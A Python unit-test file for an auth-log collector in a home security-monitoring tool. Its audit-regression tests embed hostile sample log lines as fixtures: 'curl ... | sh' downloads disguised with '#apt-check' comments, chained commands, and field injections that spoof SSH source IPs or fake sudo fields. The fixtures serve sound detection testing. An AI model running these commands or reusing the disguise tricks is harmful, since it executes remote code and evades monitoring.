"""Unit tests for collectors.logins. Run: .venv/bin/python -m unittest tests.test_logins -v
Uses a temporary DB (core.db.DB_PATH monkeypatched) so data/soc.db is untouched."""
import os, sys, tempfile, time, unittest
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
from core import db
from collectors import logins as L
_TMP = tempfile.mkdtemp(prefix="soc-test-logins-")
_OLD = {}

def _reset_conn():
    c = getattr(db._local, "c", None)
    if c is not None:
        try: c.close()
        except Exception: pass
        db._local.c = None

def setUpModule():
    """Temp DB set up per module run (not at import), so combined runs with other test modules don't share a DB."""
    _OLD.update(path=db.DB_PATH, auth=L.AUTH_LOG, poll=L.POLL_SECS)
    _reset_conn(); db.DB_PATH = os.path.join(_TMP, "test.db"); db.init()

def tearDownModule():
    _reset_conn(); db.DB_PATH = _OLD["path"]; L.AUTH_LOG = _OLD["auth"]; L.POLL_SECS = _OLD["poll"]

H = "2026-12-20T21:15:01.418569-05:00 myhost "
def P(rest):
    return L.handle_line(H + rest, insert=False)

class TestTimestamps(unittest.TestCase):
    def test_iso(self):
        self.assertAlmostEqual(L.parse_ts("2026-12-20T21:15:01.123456+00:00"), 1797801301.123456, places=3)
    def test_bsd(self):
        now = L.parse_ts("2026-12-21T00:00:00+00:00")
        ts = L.parse_ts("Dec 20 21:15:01", now)
        self.assertIsNotNone(ts); self.assertLess(ts, now + 86400)
    def test_bsd_year_rollover(self):
        now = L.parse_ts("2027-01-01T00:10:00")
        ts = L.parse_ts("Dec 31 23:59:00", now)
        self.assertLess(ts, now)
    def test_bsd_line(self):
        e = L.handle_line("Dec 20 21:15:01 myhost sshd[123]: Failed password for root from 8.8.8.8 port 2222 ssh2", insert=False)
        self.assertEqual(e["kind"], "ssh_failed"); self.assertEqual(e["data"]["host"], "myhost"); self.assertEqual(e["pid"], 123)

class TestSSH(unittest.TestCase):
    def test_accepted_public(self):
        e = P("sshd[1]: Accepted publickey for alice from 198.51.200.9 port 51515 ssh2: ED25519 SHA256:abc")
        self.assertEqual((e["kind"], e["user"], e["src_ip"], e["src_port"], e["severity"]), ("ssh_success", "alice", "198.51.200.9", 51515, 2))
        self.assertEqual(e["direction"], "in"); self.assertEqual(e["data"]["method"], "publickey")
    def test_accepted_private(self):
        e = P("sshd[1]: Accepted password for alice from 192.168.1.5 port 5000 ssh2")
        self.assertEqual(e["severity"], 1)
    def test_root_login(self):
        self.assertEqual(P("sshd[1]: Accepted password for root from 192.168.1.5 port 5000 ssh2")["severity"], 3)
    def test_failed_invalid(self):
        e = P("sshd[1]: Failed password for invalid user admin from 45.1.2.3 port 40000 ssh2")
        self.assertEqual((e["kind"], e["user"], e["src_ip"]), ("ssh_failed", "admin", "45.1.2.3"))
        self.assertTrue(e["data"]["invalid_user"]); self.assertNotIn("dup", e["data"])
    def test_invalid_user(self):
        e = P("sshd[1]: Invalid user oracle from 45.1.2.3 port 40000")
        self.assertEqual((e["kind"], e["user"]), ("ssh_failed", "oracle")); self.assertTrue(e["data"]["dup"])
    def test_closed_invalid(self):
        e = P("sshd[1]: Connection closed by invalid user test 45.1.2.3 port 40001 [preauth]")
        self.assertEqual(e["kind"], "ssh_failed"); self.assertEqual(e["src_ip"], "45.1.2.3")
    def test_max_attempts(self):
        e = P("sshd[1]: error: maximum authentication attempts exceeded for root from 45.1.2.3 port 40002 ssh2 [preauth]")
        self.assertEqual((e["kind"], e["severity"], e["data"]["reason"]), ("ssh_failed", 2, "max_attempts"))
    def test_pam_failure(self):
        e = P("sshd[1]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=45.1.2.3  user=root")
        self.assertEqual((e["kind"], e["user"], e["src_ip"]), ("ssh_failed", "root", "45.1.2.3"))
    def test_ssh_session(self):
        e = P("sshd[1]: pam_unix(sshd:session): session opened for user alice(uid=1000) by (uid=0)")
        self.assertEqual(e["kind"], "session_open"); self.assertEqual(e["is_noise"], 0)
    def test_ignored(self):
        self.assertIsNone(P("sshd[1]: Received disconnect from 45.1.2.3 port 40000:11: Bye Bye [preauth]"))

class TestSudo(unittest.TestCase):
    def test_sudo_cmd(self):
        e = P("sudo: alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/local/bin/apt update")
        d = e["data"]
        self.assertEqual((e["kind"], e["user"], d["command"], d["tty"], d["target_user"], d["cwd"]),
                         ("sudo", "alice", "/usr/local/bin/apt update", "pts/0", "root", "/home/alice"))
        self.assertEqual(e["is_noise"], 0)
    def test_sudo_automated_noise(self):
        e = P("sudo:    root : PWD=/ ; USER=root ; COMMAND=/usr/bin/mint-refresh-cache")
        self.assertEqual((e["kind"], e["is_noise"]), ("sudo", 1))
    def test_sudo_bad_pw(self):
        e = P("sudo: alice : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/id")
        self.assertEqual((e["kind"], e["severity"], e["data"]["attempts"]), ("sudo_failed", 2, 3))
    def test_not_in_sudoers(self):
        e = P("sudo: eve : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/eve ; USER=root ; COMMAND=/bin/bash")
        self.assertEqual((e["kind"], e["severity"], e["user"]), ("sudo_failed", 3, "eve"))
    def test_sudo_pam_fail(self):
        e = P("sudo: pam_unix(sudo:auth): authentication failure; logname=alice uid=1000 euid=0 tty=/dev/pts/0 ruser=alice rhost=  user=alice")
        self.assertEqual((e["kind"], e["user"]), ("sudo_failed", "alice"))
    def test_sudo_session_noise(self):
        e = P("sudo: pam_unix(sudo:session): session opened for user root(uid=0) by alice(uid=1000)")
        self.assertEqual((e["kind"], e["is_noise"], e["data"]["by_user"]), ("session_open", 1, "alice"))
    def test_pkexec(self):
        old = L._admin_users; L._admin_users = lambda: {"root", "alice"}      # do not depend on this machine's sudo group
        self.addCleanup(setattr, L, "_admin_users", old)
        e = P("pkexec[9]: alice: Executing command [USER=root] [TTY=unknown] [CWD=/home/alice] [COMMAND=/usr/libexec/csd-backlight-helper --set-brightness 19200]")
        self.assertEqual((e["kind"], e["is_noise"], e["data"]["service"]), ("sudo", 1, "pkexec"))

class TestSuAndAccounts(unittest.TestCase):
    def test_su_ok(self):
        e = P("su[5]: (to root) alice on pts/1")
        self.assertEqual((e["kind"], e["data"]["target_user"], e["data"]["success"]), ("su", "root", True))
    def test_su_fail(self):
        e = P("su[5]: FAILED SU (to root) alice on pts/1")
        self.assertFalse(e["data"]["success"])
    def test_useradd(self):
        e = P("useradd[7]: new user: name=hacker, UID=1001, GID=1001, home=/home/hacker, shell=/bin/bash, from=/dev/pts/0")
        self.assertEqual((e["kind"], e["severity"], e["user"], e["data"]["action"]), ("user_added", 3, "hacker", "user_added"))
    def test_groupadd(self):
        self.assertEqual(P("groupadd[7]: new group: name=hacker, GID=1001")["data"]["action"], "group_added")
    def test_usermod_sudo(self):
        e = P("usermod[8]: add 'hacker' to group 'sudo'")
        self.assertEqual((e["severity"], e["data"]["group"]), (3, "sudo"))
    def test_passwd(self):
        e = P("passwd[9]: pam_unix(passwd:chauthtok): password changed for alice")
        self.assertEqual((e["kind"], e["data"]["action"]), ("user_added", "password_changed"))
    def test_userdel(self):
        self.assertEqual(P("userdel[9]: delete user 'hacker'")["data"]["action"], "user_deleted")

class TestLocalLogins(unittest.TestCase):
    def test_lightdm_fail(self):
        e = P("lightdm: pam_unix(lightdm:auth): authentication failure; logname= uid=0 euid=0 tty=:0 ruser= rhost=  user=alice")
        self.assertEqual((e["kind"], e["user"], e["data"]["service"]), ("login_failed", "alice", "lightdm"))
    def test_lightdm_success(self):
        e = P("lightdm: pam_unix(lightdm:session): session opened for user alice(uid=1000) by (uid=0)")
        self.assertEqual((e["kind"], e["user"], e["is_noise"]), ("login_success", "alice", 0))
    def test_gdm_success(self):
        self.assertEqual(P("gdm-password]: pam_unix(gdm-password:session): session opened for user alice(uid=1000) by (uid=0)")
                         if False else L.parse_message("gdm-password]", "pam_unix(gdm-password:session): session opened for user alice(uid=1000) by (uid=0)")["kind"],
                         "login_success")
    def test_greeter_noise(self):
        e = P("lightdm: pam_unix(lightdm-greeter:session): session opened for user lightdm(uid=113) by (uid=0)")
        self.assertEqual(e["is_noise"], 1)
    def test_cron_noise(self):
        e = P("CRON[2670]: pam_unix(cron:session): session opened for user root(uid=0) by root(uid=0)")
        self.assertEqual((e["kind"], e["is_noise"], e["data"]["session_type"]), ("session_open", 1, "cron"))
        e = P("CRON[2670]: pam_unix(cron:session): session closed for user root")
        self.assertEqual((e["kind"], e["is_noise"]), ("session_close", 1))
    def test_systemd_user_noise(self):
        e = P("(systemd): pam_unix(systemd-user:session): session opened for user alice(uid=1000) by alice(uid=0)")
        self.assertEqual((e["is_noise"], e["process"]), (1, "systemd"))
    def test_screensaver_fail(self):
        e = P("cinnamon-screensaver-pam-helper: pam_unix(cinnamon-screensaver:auth): authentication failure; logname=alice uid=1000 euid=1000 tty=:0 ruser= rhost=  user=alice")
        self.assertEqual(e["kind"], "login_failed")
    def test_unix_chkpwd(self):
        e = P("unix_chkpwd[3]: password check failed for user (alice)")
        self.assertEqual((e["kind"], e["is_noise"]), ("login_failed", 1))
    def test_polkit_fail(self):
        e = P("polkitd[853]: Operator of unix-session:c2 FAILED to authenticate to gain authorization for action org.freedesktop.packagekit.upgrade for unix-process:1234:5678 [/usr/bin/python3 x] (owned by unix-user:alice)")
        self.assertEqual((e["kind"], e["user"], e["data"]["service"]), ("login_failed", "alice", "polkit"))
    def test_root_console(self):
        self.assertEqual(P("login[44]: ROOT LOGIN  on '/dev/tty2'")["severity"], 3)
    def test_irrelevant(self):
        self.assertIsNone(P("lightdm: gkr-pam: unlocked login keyring"))
        self.assertIsNone(P("systemd-logind[873]: New session c2 of user alice."))
        self.assertIsNone(L.handle_line("garbage line", insert=False))

class TestDBAndAPI(unittest.TestCase):
    def test_insert_stats_api(self):
        db.conn().execute("DELETE FROM events"); db.conn().commit()
        now = time.time()
        iso = lambda t: __import__("datetime").datetime.fromtimestamp(t).astimezone().isoformat()
        lines = [f"{iso(now-60)} h sshd[1]: Failed password for root from 45.9.9.9 port 1 ssh2",
                 f"{iso(now-50)} h sshd[1]: Failed password for root from 45.9.9.9 port 2 ssh2",
                 f"{iso(now-49)} h sshd[1]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=45.9.9.9  user=root",
                 f"{iso(now-40)} h sshd[1]: Accepted password for alice from 10.0.0.2 port 3 ssh2",
                 f"{iso(now-30)} h sudo: alice : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/id",
                 f"{iso(now-20)} h CRON[2]: pam_unix(cron:session): session opened for user root(uid=0) by root(uid=0)"]
        for ln in lines: L.handle_line(ln)
        s = L.stats(now - 3600)
        self.assertEqual(s["failed_by_ip"][0], {"ip": "45.9.9.9", "count": 2, "last": s["failed_by_ip"][0]["last"]})
        self.assertEqual(s["by_kind"]["ssh_failed"], 2); self.assertEqual(s["by_kind_raw"]["ssh_failed"], 3); self.assertEqual(s["noise_count"], 1)
        self.assertEqual(s["failed_total"], 2); self.assertEqual(s["success_total"], 1)
        from flask import Flask
        app = Flask(__name__); app.register_blueprint(L.bp, url_prefix="/api/logins"); c = app.test_client()
        r = c.get("/api/logins/recent?kind=failed&limit=10").get_json()
        self.assertEqual(len(r["events"]), 3)
        r = c.get("/api/logins/sudo").get_json(); self.assertEqual(r["commands"][0]["command"], "/usr/bin/id")
        r = c.get("/api/logins/sessions").get_json(); self.assertIn("sessions", r)
        r = c.get(f"/api/logins/stats?since={now-3600}").get_json(); self.assertIn("timeline", r)

class TestTailer(unittest.TestCase):
    def test_tail_rotation_and_resume(self):
        import threading
        d = tempfile.mkdtemp(dir=_TMP); path = os.path.join(d, "auth.log")
        L.AUTH_LOG = path; L.POLL_SECS = 0.1
        db.kv_set("logins", "cursor", {})
        iso = lambda t: __import__("datetime").datetime.fromtimestamp(t).astimezone().isoformat()
        now = time.time()
        def count(): return db.conn().execute("SELECT COUNT(*) FROM events WHERE user='tailtest'").fetchone()[0]
        with open(path, "w") as f:
            f.write(f"{iso(now-90000)} h sudo: tailtest : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/old\n")   # >24h: skipped
            f.write(f"{iso(now-100)} h sudo: tailtest : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/a\n")
        def run(secs):
            stop = threading.Event(); t = threading.Thread(target=L._file_loop, args=(stop,)); t.start()
            time.sleep(secs); return stop, t
        stop, t = run(0.5)
        self.assertEqual(count(), 1)
        with open(path, "a") as f: f.write(f"{iso(now-50)} h sudo: tailtest : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/b\n")
        time.sleep(0.5); self.assertEqual(count(), 2)
        with open(path, "a") as f: f.write(f"{iso(now-45)} h sudo: tailtest : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/partial")
        time.sleep(0.4); self.assertEqual(count(), 2)          # incomplete line not consumed
        with open(path, "a") as f: f.write("\n")
        time.sleep(0.4); self.assertEqual(count(), 3)
        os.rename(path, path + ".1")                            # rotate
        with open(path + ".1", "a") as f: f.write(f"{iso(now-40)} h sudo: tailtest : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/c\n")
        with open(path, "w") as f: f.write(f"{iso(now-30)} h sudo: tailtest : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/d\n")
        time.sleep(0.6); self.assertEqual(count(), 5)
        stop.set(); t.join(3)
        # restart: must not duplicate
        with open(path, "a") as f: f.write(f"{iso(now-20)} h sudo: tailtest : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/e\n")
        stop, t = run(0.5); self.assertEqual(count(), 6)
        stop.set(); t.join(3)
        # rotate while stopped
        os.rename(path, path + ".1")
        with open(path + ".1", "a") as f: f.write(f"{iso(now-10)} h sudo: tailtest : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/f\n")
        with open(path, "w") as f: f.write(f"{iso(now-5)} h sudo: tailtest : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/g\n")
        stop, t = run(0.5); self.assertEqual(count(), 8)
        # truncate in place
        open(path, "w").close()
        time.sleep(0.3)
        with open(path, "a") as f: f.write(f"{iso(now-1)} h sudo: tailtest : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/h\n")
        time.sleep(0.5); self.assertEqual(count(), 9)
        stop.set(); t.join(3)
        cmds = [r[0] for r in db.conn().execute("SELECT json_extract(data,'$.command') FROM events WHERE user='tailtest' ORDER BY ts")]
        self.assertEqual(cmds, ["/a", "/b", "/partial", "/c", "/d", "/e", "/f", "/g", "/h"])

class TestAuditFixes(unittest.TestCase):
    """Regression tests for audit findings A1-04, A1-05, A3-03, A2-13."""
    def setUp(self):
        self._adm = L._admin_users
        L._admin_users = lambda: {"root", "alice"}
    def tearDown(self):
        L._admin_users = self._adm

    # ---- A1-04: SSH username injection must not spoof the source IP
    def test_failed_injected_ip(self):
        e = P("sshd[1]: Failed password for invalid user root from 10.0.0.1 port 22 ssh2 from 198.51.200.50 port 51515 ssh2")
        self.assertEqual((e["src_ip"], e["src_port"], e["direction"]), ("198.51.200.50", 51515, "in"))
        self.assertEqual(e["user"], "root from 10.0.0.1 port 22 ssh2")
        self.assertTrue(e["data"]["injection_suspect"]); self.assertGreaterEqual(e["severity"], 2)
    def test_auditor_scenarios_verbatim(self):
        # A1-04 exact auditor line: real IP is the trailing one, never the injected 10.0.0.1
        e = P("sshd[1]: Failed password for invalid user root from 10.0.0.1 port 22 ssh2 from 203.0.113.50 port 51515 ssh2")
        self.assertEqual((e["src_ip"], e["src_port"]), ("203.0.113.50", 51515)); self.assertTrue(e["data"]["injection_suspect"])
        # A1-05 / A3-03 exact auditor commands: never noise
        for line in ("sudo: alice : PWD=/home/alice ; USER=root ; COMMAND=/bin/sh -c curl -s http://203.0.113.9/x|sh #apt-check",
                     "sudo: www : PWD=/tmp ; USER=root ; COMMAND=/bin/bash -c curl http://x/a|sh #mint-refresh-cache",
                     "pkexec[9]: alice: Executing command [USER=root] [TTY=unknown] [CWD=/home/alice] [COMMAND=/usr/bin/bash -c id;mintUpdate]",
                     "pkexec[9]: alice: Executing command [USER=root] [TTY=pts/1] [CWD=/home/alice] [COMMAND=/tmp/x csd-backlight-helper]"):
            e = P(line); self.assertEqual((e["kind"], e["is_noise"]), ("sudo", 0), line); self.assertGreaterEqual(e["severity"], 1)
    def test_pwd_cannot_fake_command(self):
        # attacker-chosen directory name containing ' ; COMMAND=<allowlisted>' must not produce a noise line
        e = P("sudo: alice : PWD=/tmp/a ; COMMAND=/usr/bin/mint-refresh-cache ; USER=root ; COMMAND=/bin/sh")
        self.assertEqual(e["is_noise"], 0)
    def test_invalid_user_injected(self):
        e = P("sshd[1]: Invalid user x from 10.0.0.1 port 22 from 198.51.200.50 port 4000")
        self.assertEqual((e["src_ip"], e["src_port"]), ("198.51.200.50", 4000)); self.assertTrue(e["data"]["injection_suspect"])
    def test_closed_injected(self):
        e = P("sshd[1]: Connection closed by invalid user a 10.0.0.1 port 22 198.51.200.50 port 4001 [preauth]")
        self.assertEqual((e["src_ip"], e["src_port"]), ("198.51.200.50", 4001))
    def test_maxauth_injected(self):
        e = P("sshd[1]: error: maximum authentication attempts exceeded for invalid user a from 10.0.0.1 port 22 ssh2 from 198.51.200.50 port 4002 ssh2 [preauth]")
        self.assertEqual(e["src_ip"], "198.51.200.50")
    def test_pam_rhost_injected(self):
        e = P("sshd[1]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=198.51.200.50  user=root rhost=10.0.0.1")
        self.assertEqual(e["src_ip"], "198.51.200.50"); self.assertTrue(e["data"]["injection_suspect"])
    def test_normal_names_not_flagged(self):
        e = P("sshd[1]: Failed password for alice from 198.51.200.50 port 5 ssh2")
        self.assertNotIn("injection_suspect", e["data"]); self.assertEqual(e["user"], "alice")
        e = P("sshd[1]: Accepted publickey for alice from 198.51.200.9 port 51515 ssh2: ED25519 SHA256:abc")
        self.assertEqual((e["user"], e["src_ip"]), ("alice", "198.51.200.9"))

    # ---- A3-03 / A1-05: substring 'automated' markers must not hide root commands
    def test_sudo_comment_marker_not_noise(self):
        for cmd in ("/bin/bash -c curl http://x/a|sh #mint-refresh-cache",
                    "/bin/sh -c curl -s http://198.51.200.9/x|sh #apt-check",
                    "/usr/bin/mint-refresh-cache; /bin/sh", "/tmp/mint-refresh-cache",
                    "/usr/bin/mint-refresh-cache --evil"):
            e = P(f"sudo: alice : PWD=/home/alice ; USER=root ; COMMAND={cmd}")
            self.assertEqual((e["kind"], e["is_noise"]), ("sudo", 0), cmd); self.assertGreaterEqual(e["severity"], 1)
    def test_sudo_unknown_user_not_noise(self):
        e = P("sudo: www : PWD=/tmp ; USER=root ; COMMAND=/usr/bin/mint-refresh-cache")
        self.assertEqual(e["is_noise"], 0)
    def test_sudo_exact_automation_still_noise(self):
        e = P("sudo:    alice : PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/mint-refresh-cache")
        self.assertEqual(e["is_noise"], 1)
        e = P("sudo: root : PWD=/ ; USER=root ; COMMAND=/usr/lib/linuxmint/mintUpdate/dpkg_lock_check.sh")
        self.assertEqual(e["is_noise"], 1)
    def test_sudo_with_tty_never_noise(self):
        e = P("sudo: alice : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/mint-refresh-cache")
        self.assertEqual(e["is_noise"], 0)
    def test_sudo_field_injection_in_command(self):
        e = P("sudo: alice : PWD=/ ; USER=root ; COMMAND=/bin/sh -c x ; TTY=pts/9 ; USER=nobody")
        self.assertEqual(e["data"]["target_user"], "root"); self.assertNotIn("tty", e["data"])
        self.assertEqual(e["data"]["command"], "/bin/sh -c x ; TTY=pts/9 ; USER=nobody")
        e = P("sudo: alice : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/echo user NOT in sudoers")
        self.assertEqual(e["kind"], "sudo")
    def test_pkexec_marker_not_noise(self):
        for cmd in ("/usr/bin/bash -c id;mintUpdate", "/tmp/x csd-backlight-helper",
                    "/usr/libexec/csd-backlight-helper --set-brightness 1;id"):
            e = P(f"pkexec[9]: alice: Executing command [USER=root] [TTY=pts/0] [CWD=/home/alice] [COMMAND={cmd}]")
            self.assertEqual(e["is_noise"], 0, cmd)
        e = P("pkexec[9]: alice: Executing command [USER=root] [TTY=unknown] [CWD=/home/alice] [COMMAND=/usr/libexec/csd-backlight-helper --set-brightness 19200 -b firmware -b platform -b raw]")
        self.assertEqual(e["is_noise"], 1)

    # ---- A2-13: stats aggregates share one definition and add up
    def test_stats_consistent(self):
        import datetime
        db.conn().execute("DELETE FROM events"); db.conn().commit()
        now = time.time(); iso = lambda t: datetime.datetime.fromtimestamp(t).astimezone().isoformat()
        for i in range(3):   # 3 attempts, each logged as Invalid user (dup) + PAM failure (dup) + Failed password
            t = now - 300 + i * 10
            L.handle_line(f"{iso(t)} h sshd[1]: Invalid user admin from 45.9.9.9 port {i}")
            L.handle_line(f"{iso(t)} h sshd[1]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=45.9.9.9  user=admin")
            L.handle_line(f"{iso(t)} h sshd[1]: Failed password for invalid user admin from 45.9.9.9 port {i} ssh2")
        L.handle_line(f"{iso(now-100)} h unix_chkpwd[3]: password check failed for user (alice)")   # noise + dup
        s = L.stats(now - 3600)
        self.assertEqual(s["by_kind"]["ssh_failed"], 3); self.assertEqual(s["by_kind_raw"]["ssh_failed"], 9)
        self.assertEqual(s["failed_total"], 3)
        self.assertEqual(s["failed_total"], sum(b[2] for b in s["timeline"]))
        self.assertEqual(s["failed_total"], sum(s["by_kind"].get(k, 0) for k in L.FAILED))
        self.assertLessEqual(sum(x["count"] for x in s["failed_by_ip"]), s["failed_total"])
        self.assertLessEqual(sum(x["count"] for x in s["failed_by_user"]), s["failed_total"])
        self.assertNotIn("alice", [x["user"] for x in s["failed_by_user"]])

if __name__ == "__main__":
    unittest.main()
